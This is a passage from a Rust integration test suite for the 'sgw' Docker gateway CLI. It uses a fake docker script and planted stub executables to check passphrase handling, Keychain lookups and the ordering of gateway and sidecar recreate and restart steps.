      "{{{{.Name}}}}") case "$4" in sc-*|sn-*) echo "/proj-${{4#s?-}}-1" ;; rs?-*) echo "/proj-${{4#rs?-}}-2" ;; *) echo "/proj-sekimore-gw-1" ;; esac ;;
      "{{{{.State.Status}}}}") echo running ;;
      # #873: dev's privileged: true for the ids FAKE_PRIVILEGED_IDS names (another project's
      # dev always), else FAKE_PRIVILEGED (a daemon always answers); FAKE_INSPECT_FAILS names
      # ids docker cannot inspect
      "{{{{.HostConfig.Privileged}}}}")
        case " ${{FAKE_INSPECT_FAILS:-}} " in *" $4 "*) echo "Error: No such object: $4" >&2; exit 1 ;; esac
        case " otherdev ${{FAKE_PRIVILEGED_IDS:-}} " in *" $4 "*) echo true ;; *) echo "${{FAKE_PRIVILEGED:-false}}" ;; esac ;;
      # #776: a container's mounts, as Docker 29 prints them: FAKE_MOUNTS (gateway and dev alike)
      "{{{{json .Mounts}}}}") printf '%b' "${{FAKE_MOUNTS:-}}" ;;
      # #741: the volume at the gateway's /data
      *Mounts*'"/data"'*) echo "${{FAKE_DATA_VOLUME-gateway-data-sgw-sample}}" ;;
      "{{{{.RestartCount}}}}") case " ${{FAKE_CRASHING:-}} " in *" ${{4#s?-}} "*) echo 3 ;; *) echo 0 ;; esac ;;
      # #760: each container's networks, and dev's environment
      *"println \$k"*) echo "proj_devcontainer_internal-net 172.18.0.2" ;;
      *Config.Env*) printf 'PATH=/usr/bin\n%b' "${{FAKE_DEV_ENV:-}}" ;;
      *) echo "" ;;
    esac ;;
  "port cid123")
    # #750: FAKE_PORT replaces the bindings; empty, the port is not published (docker exits 1);
    # "fail", docker itself fails; "none-lower", unpublished as a newer docker words it
    p="${{FAKE_PORT-0.0.0.0:8091\n[::]:8091\n}}"
    [ "$p" = none-lower ] && {{ echo "no public port '8080/tcp' published for cid123" >&2; exit 1; }}
    [ "$p" = fail ] && {{ echo "Cannot connect to the Docker daemon" >&2; exit 1; }}
    [ -z "$p" ] && {{ echo "Error: No public port '8080/tcp' published for cid123" >&2; exit 1; }}
    printf '%b' "$p" ;;
  "exec -i")
    if [ ! -t 0 ]; then cat | sed 's/^/STDIN: /' >> "{log}"; fi ;;
esac
exit 0
"#,
        log = log.display(),
        wd = project.join(".devcontainer").display(),
    );
    write_executable(&bin.join("docker"), script.as_bytes());
    Fixture {
        _tmp: tmp,
        project,
        bin,
        log,
    }
}

/// Puts an executable at `path` without this process ever holding it open for writing.
///
/// A file this process has open for writing is inherited by every child another test thread
/// forks at that moment, until that child execs; running the file meanwhile fails with ETXTBSY
/// ("Text file busy"). So the bytes are staged under another name and `cp` writes the file in a
/// process of its own, which no thread of this one can fork.
fn write_executable(path: &Path, contents: &[u8]) {
    use std::os::unix::fs::PermissionsExt;
    let staged = path.with_extension("staged");
    std::fs::write(&staged, contents).unwrap();
    let cp = Command::new("cp").arg(&staged).arg(path).status().unwrap();
    assert!(cp.success(), "cp {} {}", staged.display(), path.display());
    std::fs::remove_file(&staged).unwrap();
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
}

fn sgw(f: &Fixture, args: &[&str]) -> Command {
    sgw_as(Path::new(env!("CARGO_BIN_EXE_sgw")), f, args)
}

/// `sgw()` with another copy of the binary (one a self-update may replace).
fn sgw_as(program: &Path, f: &Fixture, args: &[&str]) -> Command {
    let mut c = Command::new(program);
    let path = format!(
        "{}:{}",
        f.bin.display(),
        std::env::var("PATH").unwrap_or_default()
    );
    c.env("PATH", path)
        .env_remove("DEVCONTAINER")
        .env_remove("SGW_FORCE")
        .env_remove("SEKIMORE_COLOR")
        .env_remove("NO_COLOR")
        // #760: the probes hand dev's token to docker in the client's environment; whatever
        // this one holds is not dev's
        .env_remove("SEKIMORE_TOKEN")
        .env("SEKIMORE_LANG", "en")
        .env("SGW_TEST_SETTLE_MS", "0")
        // #741: the host's key and records: the fixture's, never the real home's
        .env("XDG_CONFIG_HOME", f._tmp.path().join("host-config"))
        // #768: the key in its file, as off macOS; never the login Keychain of a Mac running
        // these tests. `keychain()` puts a fake one in
        .env("SGW_TEST_KEYSTORE", "file")
        // #793: the gateway's side of the configurations, run for real by the fake docker
        .env("FAKE_RELAY", env!("CARGO_BIN_EXE_sekimore-relay"))
        // a gateway image from before it, unless a test of #793 says otherwise (`config_cmd`)
        .env("FAKE_NO_CONFIG_APPROVALS", "1")
        // #783: the passphrase likewise: no Keychain unless a test puts a fake one in
        .env("SGW_TEST_PASSPHRASE_KEYCHAIN", "none")
        // #790: docker is the fake by a fixed path, as on a host; never one found on PATH. The
        // checks it passes are the real ones (SGW_DOCKER would skip them)
        .env("SGW_TEST_DOCKER_CANDIDATES", f.bin.join("docker"))
        .env("SGW_TEST_DOCKER_PLUGIN_DIRS", "")
        .env("SGW_TEST_SYSTEM_PLUGIN_DIRS", "")
        .env("SGW_TEST_SHARED_DIRS", "")
        // #800: sgw judged as if it were root's, as install.sh puts it: the built one is in
        // target/, which is the user's
        .env("SGW_TEST_EXE", "/usr/bin/env")
        // #814: never the File sharing of a Mac running these tests; `desktop_settings` sets one
        .env("SGW_TEST_DESKTOP_MAC", "0")
        .env("SGW_TEST_DESKTOP_INSTALLED", "0")
        .env_remove("SGW_DOCKER")
        .env_remove("SGW_DOCKER_HOST")
        .env_remove("DOCKER_HOST")
        .env_remove("DOCKER_CONTEXT")
        // the daemon: the default socket, never the context of the machine running the tests
        .env("DOCKER_CONFIG", f._tmp.path().join("no-docker-config"))
        .current_dir(&f.project)
        .args(args);
    c
}

fn log(f: &Fixture) -> String {
    std::fs::read_to_string(&f.log).unwrap_or_default()
}

#[test]
fn check_runs_the_relay_in_the_gateway_without_a_pty_when_piped() {
    let f = fixture();
    let out = sgw(&f, &["check"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    // found by the service among every container, this stack's by its working directory (not
    // the other project's that also runs), then exec'd with -i (stdin and stdout are pipes here)
    assert!(
        log.contains("ps -a --filter label=com.docker.compose.service=sekimore-gw --format"),
        "{log}"
    );
    assert!(!log.contains("other9"), "{log}");
    assert!(
        log.contains("exec -i cid123 sekimore-relay check --config /etc/sekimore/config.yml\n"),
        "{log}"
    );
    // the Docker CLI's hints are off on every call (base #102)
    assert!(!log.contains("HINTS=unset"), "{log}");
    assert!(log.contains("HINTS=false"), "{log}");
}

/// The colour decision is made on the host, where the terminal is: piped, nothing is said;
/// NO_COLOR is handed through when set (the relay inside cannot see the host's stdout).
#[test]
fn colour_is_decided_on_the_host() {
    let f = fixture();
    let out = sgw(&f, &["check"]).env("NO_COLOR", "1").output().unwrap();
    assert!(out.status.success());
    assert!(log(&f).contains(
        "exec -i -e NO_COLOR=1 cid123 sekimore-relay check --config /etc/sekimore/config.yml\n"
    ));
    let f = fixture();
    let out = sgw(&f, &["check"])
        .env("SEKIMORE_COLOR", "always")
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(log(&f).contains("exec -i -e SEKIMORE_COLOR=always cid123 sekimore-relay check --config /etc/sekimore/config.yml\n"));
}

#[test]
fn arguments_pass_through_to_the_relay_subcommand() {
    let f = fixture();
    let out = sgw(&f, &["revoke", "--label", "skm_abc"]).output().unwrap();
    assert!(out.status.success());
    assert!(log(&f).contains("exec -i cid123 sekimore-relay revoke --label skm_abc\n"));
    let out = sgw(
        &f,
        &["relay", "keyscan", "bastion.example.net", "--port", "2222"],
    )
    .output()
    .unwrap();
    assert!(out.status.success());
    assert!(log(&f).contains("sekimore-relay keyscan bastion.example.net --port 2222\n"));
}

/// #230: a command that reads from the terminal refuses a piped stdin instead of hanging or
/// reading garbage — and says so.
#[test]
fn an_interactive_command_refuses_a_pipe() {
    let f = fixture();
    let out = sgw(&f, &["unlock"]).output().unwrap();
    assert!(!out.status.success());
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("needs a terminal on stdin"), "{err}");
    assert!(
        !log(&f).contains("sekimore-relay unlock"),
        "nothing was run"
    );
    // --stdin is the exception, by design
    let out = sgw(&f, &["unlock", "--stdin"]).output().unwrap();
    assert!(out.status.success());
    assert!(log(&f).contains("exec -i cid123 sekimore-relay unlock --stdin\n"));
}

/// The passphrase goes down docker exec's stdin and appears in no argv.
#[test]
fn unlock_auto_pipes_the_stored_passphrase_and_never_names_it() {
    let f = fixture();
    let dir = f.project.join("secrets");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("proj.passphrase"), "correct horse\n").unwrap();
    let out = sgw(&f, &["unlock-auto"])
        .env("SGW_PASSPHRASE_DIR", &dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("unlocking from"), "{stdout}");
    let log = log(&f);
    assert!(
        log.contains("exec -i cid123 sekimore-relay unlock --stdin\n"),
        "{log}"
    );
    assert!(log.contains("STDIN: correct horse\n"), "{log}");
    let argv_lines: Vec<&str> = log.lines().filter(|l| l.starts_with("exec")).collect();
    assert!(
        !argv_lines.iter().any(|l| l.contains("correct horse")),
        "{log}"
    );
    assert!(!stdout.contains("correct horse"));
}

#[test]
fn unlock_auto_with_nothing_stored_exits_zero_and_says_where_it_looked() {
    let f = fixture();
    let out = sgw(&f, &["unlock-auto"])
        .env("SGW_PASSPHRASE_DIR", f.project.join("nowhere"))
        .output()
        .unwrap();
    assert!(out.status.success());
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains("no passphrase stored for 'proj'"),
        "{stdout}"
    );
    assert!(!log(&f).contains("unlock"), "no unlock was attempted");
}

/// #783: a `security` that logs its argv and, asked for the passphrase from the login
/// keychain exactly so, prints `pass`. FAKE_KEYCHAIN: "none" answers as macOS's `security` does
/// for no item (44), "locked" as for a Keychain it cannot ask (36); both shapes from memory,
/// as in `keychain()`.
fn passphrase_security(f: &Fixture, pass: &str) -> PathBuf {
    let log = f._tmp.path().join("passphrase-security.log");
    let script = format!(
        r#"#!/usr/bin/env bash
printf 'ARGV: %s\n' "$*" >> "{log}"
[ "$*" = "find-generic-password -s sekimore-gw -a proj -w login.keychain" ] || exit 99
case "${{FAKE_KEYCHAIN:-}}" in
  none) echo "security: SecKeychainSearchCopyNext: The specified item could not be found in the keychain." >&2; exit 44 ;;
  locked) echo "security: SecKeychainSearchCopyNext: User interaction is not allowed." >&2; exit 36 ;;
esac
printf '%s\n' '{pass}'
"#,
        log = log.display(),
    );
    write_executable(&f.bin.join("security"), script.as_bytes());
    log
}

/// #783: a `security` earlier on PATH than /usr/bin (a home directory there is dev's to write)
/// is never run: the Keychain is asked through `/usr/bin/security` by its path. Off macOS there
/// is no Keychain, and the passphrase comes from the file. Not on a Mac: there this would ask
/// the real login Keychain.
#[cfg(not(target_os = "macos"))]
#[test]
fn unlock_auto_never_runs_a_security_found_on_path() {
    let f = fixture();
    let slog = passphrase_security(&f, "from the planted one");
    let dir = f.project.join("secrets");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("proj.passphrase"), "correct horse\n").unwrap();
    let out = sgw(&f, &["unlock-auto"])
        .env_remove("SGW_TEST_PASSPHRASE_KEYCHAIN")
        .env("SGW_PASSPHRASE_DIR", &dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        !slog.exists(),
        "{}",
        std::fs::read_to_string(&slog).unwrap()
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("proj.passphrase"), "{stdout}");
    let log = log(&f);
    assert!(log.contains("STDIN: correct horse\n"), "{log}");
    assert!(!log.contains("planted"), "{log}");
}

/// #783: a `secret-tool` that logs it was run and answers a passphrase.
fn planted_secret_tool(f: &Fixture) -> PathBuf {
    let log = f._tmp.path().join("secret-tool.log");
    let script = format!(
        "#!/usr/bin/env bash\nprintf 'ARGV: %s\\n' \"$*\" >> \"{}\"\necho from-secret-tool\n",
        log.display()
    );
    write_executable(&f.bin.join("secret-tool"), script.as_bytes());
    log
}

/// #783: on a Mac, a `secret-tool` on PATH can only be a planted one: with nothing in the
/// Keychain it is not run, and unlock-auto says nothing is stored. Off a Mac the same
/// `secret-tool` is the Secret Service, and is asked.
#[test]
fn on_a_mac_a_secret_tool_on_path_is_never_run() {
    let f = fixture();
    passphrase_security(&f, "unused");
    let stlog = planted_secret_tool(&f);
    let out = sgw(&f, &["unlock-auto"])
        .env("SGW_TEST_PASSPHRASE_KEYCHAIN", "keychain")
        .env("FAKE_KEYCHAIN", "none")
        .env("SGW_PASSPHRASE_DIR", f.project.join("nowhere"))
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains("no passphrase stored for 'proj'")
            && stdout.contains("(asked: the macOS Keychain)"),
        "{stdout}"
    );
    assert!(
        !stlog.exists(),
        "{}",
        std::fs::read_to_string(&stlog).unwrap()
    );
    assert!(!log(&f).contains("unlock"), "{}", log(&f));

    // off a Mac, #799: one found on PATH only is not run either
    let out = sgw(&f, &["unlock-auto"])
        .env("SGW_PASSPHRASE_DIR", f.project.join("nowhere"))
        .env(
            "SGW_TEST_SYSTEM_BIN_DIRS",
            f._tmp.path().join("no-such-dir"),
        )
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(!stlog.exists());
    // the same secret-tool in the system's directories answers
    let out = sgw(&f, &["unlock-auto"])
        .env("SGW_PASSPHRASE_DIR", f.project.join("nowhere"))
        // with the system's own after it: the fake runs through /usr/bin/env bash
        .env(
            "SGW_TEST_SYSTEM_BIN_DIRS",
            format!("{}:/usr/bin:/bin", f.bin.display()),
        )
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(stlog.exists());
    assert!(log(&f).contains("STDIN: from-secret-tool\n"), "{}", log(&f));
}

/// #783: a Keychain that did not answer (locked, no way to ask) is not "nothing stored": the
/// unlock fails and says what `security` said, and nothing else is asked.
#[test]
fn unlock_auto_on_a_keychain_that_did_not_answer_fails_and_says_why() {
    let f = fixture();
    passphrase_security(&f, "unused");
    let stlog = planted_secret_tool(&f);
    let out = sgw(&f, &["unlock-auto"])
        .env("SGW_TEST_PASSPHRASE_KEYCHAIN", "keychain")
        .env("FAKE_KEYCHAIN", "locked")
        .env("SGW_PASSPHRASE_DIR", f.project.join("nowhere"))
        .output()
        .unwrap();
    assert!(!out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains("did not answer (security: SecKeychainSearchCopyNext: User interaction is not allowed.)"),
        "{stderr}"
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(!stdout.contains("no passphrase stored"), "{stdout}");
    assert!(!stlog.exists());
    assert!(!log(&f).contains("unlock"), "{}", log(&f));
}

/// #783: the Keychain's passphrase is read from the login keychain by name, and goes on only
/// down docker exec's stdin: in no argv, of `security` or of docker.
#[test]
fn unlock_auto_reads_the_login_keychain_and_names_the_passphrase_in_no_argv() {
    let f = fixture();
    let slog = passphrase_security(&f, "correct horse");
    let out = sgw(&f, &["unlock-auto"])
        .env("SGW_TEST_PASSPHRASE_KEYCHAIN", "keychain")
        .env("SGW_PASSPHRASE_DIR", f.project.join("nowhere"))
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains("unlocking from the macOS Keychain"),
        "{stdout}"
    );
    assert_eq!(
        std::fs::read_to_string(&slog).unwrap(),
        "ARGV: find-generic-password -s sekimore-gw -a proj -w login.keychain\n"
    );
    let log = log(&f);
    assert!(log.contains("STDIN: correct horse\n"), "{log}");
    assert!(
        !log.lines()
            .filter(|l| !l.starts_with("STDIN: "))
            .any(|l| l.contains("correct horse")),
        "{log}"
    );
    assert!(!stdout.contains("correct horse"), "{stdout}");
}

#[test]
fn config_runs_the_relay_s_config_in_the_gateway() {
    // #355: the configuration is its own command, apart from check's state
    let f = fixture();
    let out = sgw(&f, &["config"]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    assert!(
        log.contains("exec -i cid123 sekimore-relay config\n"),
        "{log}"
    );
}

#[test]
fn inside_the_dev_container_it_refuses() {
    let f = fixture();
    let out = sgw(&f, &["check"])
        .env("DEVCONTAINER", "true")
        .output()
        .unwrap();
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("inside of the dev container"));
    assert!(log(&f).is_empty(), "docker was never called");
}

#[test]
fn the_dev_container_is_reached_as_the_vscode_user() {
    let f = fixture();
    let out = sgw(&f, &["dev", "cat", "/etc/hostname"]).output().unwrap();
    assert!(out.status.success());
    let log = log(&f);
    assert!(
        log.contains("--filter label=com.docker.compose.service=dev"),
        "{log}"
    );
    assert!(
        log.contains("exec -i -u vscode cid123 cat /etc/hostname\n"),
        "{log}"
    );
}

#[test]
fn port_and_id_and_project_answer_from_the_running_container() {
    let f = fixture();
    let out = sgw(&f, &["port", "sekimore-gw"]).output().unwrap();
    assert_eq!(String::from_utf8_lossy(&out.stdout).trim(), "8091");
    let out = sgw(&f, &["id", "sekimore-gw"]).output().unwrap();
    assert_eq!(String::from_utf8_lossy(&out.stdout).trim(), "cid123");
    let out = sgw(&f, &["project"]).output().unwrap();
    assert_eq!(
        String::from_utf8_lossy(&out.stdout).trim(),
        "proj_devcontainer"
    );
}

/// #480: a command sidecar's service is brought up by `sgw recreate`, after the gateway and with
/// nothing else; a configured sidecar without a service is named, and the recreate goes on.
#[test]
fn recreate_brings_up_the_command_sidecars_the_config_lists() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env(
            "FAKE_CONFIG",
            "relay:\\n  sidecars:\\n    github: {}\\n    notes: {socket: /run/sekimore-sidecars/notes.sock}\\n    s3: {}\\n",
        )
        .env(
            "FAKE_SERVICES",
            "dev\\nsekimore-gw\\nsekimore-github\\nsekimore-notes\\n",
        )
        .env("FAKE_PER_SERVICE", "1")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{stdout}{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    let lines: Vec<&str> = log.lines().collect();
    let gw = lines
        .iter()
        .position(|l| l.ends_with(" up -d --force-recreate --remove-orphans sekimore-gw"))
        .unwrap_or_else(|| panic!("the gateway first, alone: {log}"));
    let side = lines
        .iter()
        .position(|l| l.contains(" --no-deps "))
        .unwrap_or_else(|| panic!("no sidecar up: {log}"));
    assert!(side > gw, "{log}");
    // #632: the gateway's up removes this project's orphans; the sidecars' up touches nothing else
    assert!(lines[gw].starts_with("compose -p "), "{}", lines[gw]);
    assert!(
        lines[side].ends_with(" up -d --force-recreate --no-deps sekimore-github sekimore-notes"),
        "the forge relay and the command sidecar, recreated, never dev: {}",
        lines[side]
    );
    assert!(
        stdout.contains("sidecars: sekimore-github sekimore-notes"),
        "{stdout}"
    );
    assert!(
        stdout.contains("relay.sidecars.s3: the compose declares no service sekimore-s3"),
        "{stdout}"
    );
}

/// #731: a project's compose as `docker compose config --format json` gives it. The sidecars:
/// the forge relay and a built-in on the gateway's image, and `notes` on an image of its own with
/// the sockets' volume. Not dev (which shares the signing volume with the gateway), not `db`, not
/// the one-shot `migrate` on the gateway's image.
const STACK_JSON: &str = r#"{"services":{
 "sekimore-gw":{"image":"ghcr.io/amakata/sekimore-gw:0.3.2","volumes":[
   {"type":"volume","source":"sekimore-signing","target":"/run/sekimore"},
   {"type":"volume","source":"sekimore-sidecars","target":"/run/sekimore-sidecars"}]},
 "dev":{"build":{"context":"."},"volumes":[
   {"type":"volume","source":"sekimore-signing","target":"/run/sekimore"}]},
 "sekimore-github":{"image":"ghcr.io/amakata/sekimore-gw:0.3.2","restart":"unless-stopped","volumes":[
   {"type":"volume","source":"sekimore-sidecars","target":"/run/sekimore-sidecars"}]},
 "sekimore-confluence":{"image":"ghcr.io/amakata/sekimore-gw:0.3.2","restart":"unless-stopped"},
 "migrate":{"image":"ghcr.io/amakata/sekimore-gw:0.3.2","restart":"no"},
 "notes":{"image":"example/notes:1","volumes":[
   {"type":"volume","source":"sekimore-sidecars","target":"/run/sekimore-sidecars"}]},
 "db":{"image":"postgres:16","volumes":[{"type":"bind","source":"/x","target":"/run/sekimore-sidecars"}]}
}}"#;

/// The line of `log` that contains `needle`, by its index.
fn line_of(log: &str, needle: &str) -> usize {
    log.lines()
        .position(|l| l.contains(needle))
        .unwrap_or_else(|| panic!("no {needle:?} in {log}"))
}

/// #731: `sgw recreate` recreates the gateway, then every sidecar the compose declares, naming
/// each container, then points dev at the new gateway; the sidecars' images are pulled once.
#[test]
fn recreate_takes_the_gateway_then_every_sidecar_then_dev() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(out.status.success(), "{stdout}{stderr}");
    let log = log(&f);
    let gw = line_of(&log, " up -d --force-recreate --remove-orphans sekimore-gw");
    let side = line_of(&log, " up -d --force-recreate --no-deps ");
    let dev = line_of(&log, "exec -i -u vscode cid123 sh -c set -e");
    assert!(gw < side && side < dev, "{log}");
    let side_line = log.lines().nth(side).unwrap();
    assert!(
        side_line.ends_with(" --no-deps notes sekimore-confluence sekimore-github"),
        "{side_line}"
    );
    assert!(
        !side_line.contains(" dev") && !side_line.contains(" db"),
        "{side_line}"
    );
    // the gateway's image once, the own image once, nothing compose builds
    assert_eq!(
        log.matches("pull ghcr.io/amakata/sekimore-gw:0.3.2\n")
            .count(),
        1,
        "{log}"
    );
    assert!(log.contains("pull example/notes:1\n"), "{log}");
    assert!(!log.contains("pull postgres"), "{log}");
    for name in [
        "sekimore-gw",
        "notes",
        "sekimore-confluence",
        "sekimore-github",
    ] {
        assert!(
            stdout.contains(&format!("recreated: {name} (proj-{name}-1)")),
            "{name}: {stdout}"
        );
    }
    assert!(
        stdout.contains("sidecars: notes sekimore-confluence sekimore-github"),
        "{stdout}"
    );
    // the lines that were there stay
    for line in [
        "gateway: ghcr.io/amakata/sekimore-gw:0.2.46 (project=proj_devcontainer)",
        "before:  ",
        "after:   ",
    ] {
        assert!(stdout.contains(line), "{line}: {stdout}");
    }
}

/// #731: `--sidecars` recreates the sidecars alone: the gateway, dev and the store are not
/// touched, and nothing waits for the gateway.
#[test]
fn recreate_sidecars_leaves_the_gateway_dev_and_the_store_alone() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--sidecars"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_STORE", "locked")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{stdout}{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    assert!(
        log.contains(
            " up -d --force-recreate --no-deps notes sekimore-confluence sekimore-github\n"
        ),
        "{log}"
    );
    assert!(!log.contains("--remove-orphans"), "{log}");
    assert!(!log.contains("sekimore-relay ready"), "{log}");
    assert!(!log.contains("store-status"), "{log}");
    assert!(!log.contains("sgw-agent setup"), "{log}");
    assert!(
        stdout.contains("recreated: notes (proj-notes-1)"),
        "{stdout}"
    );
    assert!(!stdout.contains("recreated: sekimore-gw"), "{stdout}");
    assert!(!stdout.contains("gateway: "), "{stdout}");
}

/// #731: `--gateway` is the recreate before: no sidecar.
#[test]
fn recreate_gateway_leaves_the_sidecars_alone() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--gateway", "--no-unlock"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(out.status.success(), "{stdout}");
    let log = log(&f);
    assert!(log.contains(" --remove-orphans sekimore-gw\n"), "{log}");
    assert!(!log.contains("--no-deps"), "{log}");
    assert!(!log.contains("pull example/notes"), "{log}");
    assert!(log.contains("sgw-agent setup"), "{log}");
    assert!(
        stdout.contains("recreated: sekimore-gw (proj-sekimore-gw-1)"),
        "{stdout}"
    );
    assert!(!stdout.contains("recreated: notes"), "{stdout}");
}

/// #731: a sidecar that is not running after the recreate is named, the others still are, dev's
/// setup and the unlock still run, and the exit status says so.
#[test]
fn recreate_names_a_sidecar_that_did_not_start_and_finishes_the_rest() {
    let f = fixture();
    let out = sgw(&f, &["recreate"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_DOWN", "sekimore-confluence")
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", stored_passphrase(&f))
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("the sidecar sekimore-confluence is not running")
            && stderr.contains("proj-sekimore-confluence-1  Exited (1)"),
        "{stderr}"
    );
    assert!(
        stderr.contains("a sidecar is not running: sekimore-confluence."),
        "{stderr}"
    );
    assert!(
        stdout.contains("recreated: sekimore-github (proj-sekimore-github-1)"),
        "{stdout}"
    );
    let log = log(&f);
    assert!(log.contains("sgw-agent setup"), "{log}");
    assert!(log.contains(" sekimore-relay unlock --stdin\n"), "{log}");
}

/// #731: `sgw restart` restarts the gateway, then each sidecar's container, naming each, then
/// opens the store.
#[test]
fn restart_takes_the_gateway_then_every_sidecar() {
    let f = fixture();
    let out = sgw(&f, &["restart"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", stored_passphrase(&f))
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{stdout}{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let log = log(&f);
    let gw = position(&log, "restart cid123\n");
    let notes = position(&log, "restart sc-notes\n");
    let github = position(&log, "restart sc-sekimore-github\n");
    let unlocked = position(&log, " sekimore-relay unlock --stdin\n");
    assert!(gw < notes && notes < github && github < unlocked, "{log}");
    assert!(
        !log.contains("restart sc-dev") && !log.contains("restart sc-db"),
        "{log}"
    );
    for name in [
        "sekimore-gw",
        "notes",
        "sekimore-confluence",
        "sekimore-github",
    ] {
        assert!(
            stdout.contains(&format!("restarted: {name} (proj-{name}-1)")),
            "{name}: {stdout}"
        );
    }
}

/// #731: `--sidecars` and `--gateway` restart one side; a sidecar that does not restart, or is
/// not running, is named and the exit status says so.
#[test]
fn restart_one_side_and_name_a_sidecar_that_failed() {
    let f = fixture();
    let out = sgw(&f, &["restart", "--sidecars"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_FAIL_RESTART", "notes")
        .env("FAKE_DOWN", "sekimore-confluence")
        .env("FAKE_STORE", "locked")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    let first = log(&f);
    assert!(!first.contains("restart cid123"), "{first}");
    assert!(!first.contains("store-status"), "{first}");
    assert!(first.contains("restart sc-sekimore-github\n"), "{first}");
    assert!(
        stderr.contains("the sidecar notes (proj-notes-1) did not restart"),
        "{stderr}"
    );
    assert!(
        stderr.contains("the sidecar sekimore-confluence is not running"),
        "{stderr}"
    );
    assert!(
        stderr.contains("a sidecar is not running: notes sekimore-confluence."),
        "{stderr}"
    );
    assert!(
        stdout.contains("restarted: sekimore-github (proj-sekimore-github-1)"),
        "{stdout}"
    );

    let f = fixture();
    let out = sgw(&f, &["restart", "--gateway"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .output()
        .unwrap();
    assert!(out.status.success());
    let log = log(&f);
    assert!(log.contains("restart cid123\n"), "{log}");
    assert!(!log.contains("restart sc-"), "{log}");
    // the sidecars are not looked for (#741's check reads the compose, as JSON, around it)
    assert!(!log.contains("config --services"), "{log}");
}

/// #731: a sidecar's `up` that fails takes none of them for recreated (the old containers may
/// still run); one whose container is the one from before, or that Docker has already restarted,
/// is not taken either. Each is named, the rest is done, and the exit status is 1.
#[test]
fn recreate_takes_no_sidecar_for_recreated_that_was_not() {
    let f = fixture();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_FAIL_SIDECAR_UP", "1")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(!stdout.contains("recreated: notes"), "{stdout}");
    assert!(stdout.contains("recreated: sekimore-gw"), "{stdout}");
    assert!(
        stderr.contains("a sidecar is not running: notes sekimore-confluence sekimore-github."),
        "{stderr}"
    );
    assert!(log(&f).contains("sgw-agent setup"), "the rest is done");

    let f = fixture();
    let out = sgw(&f, &["recreate", "--sidecars"])
        .env("FAKE_COMPOSE_JSON", STACK_JSON)
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_STALE", "notes")
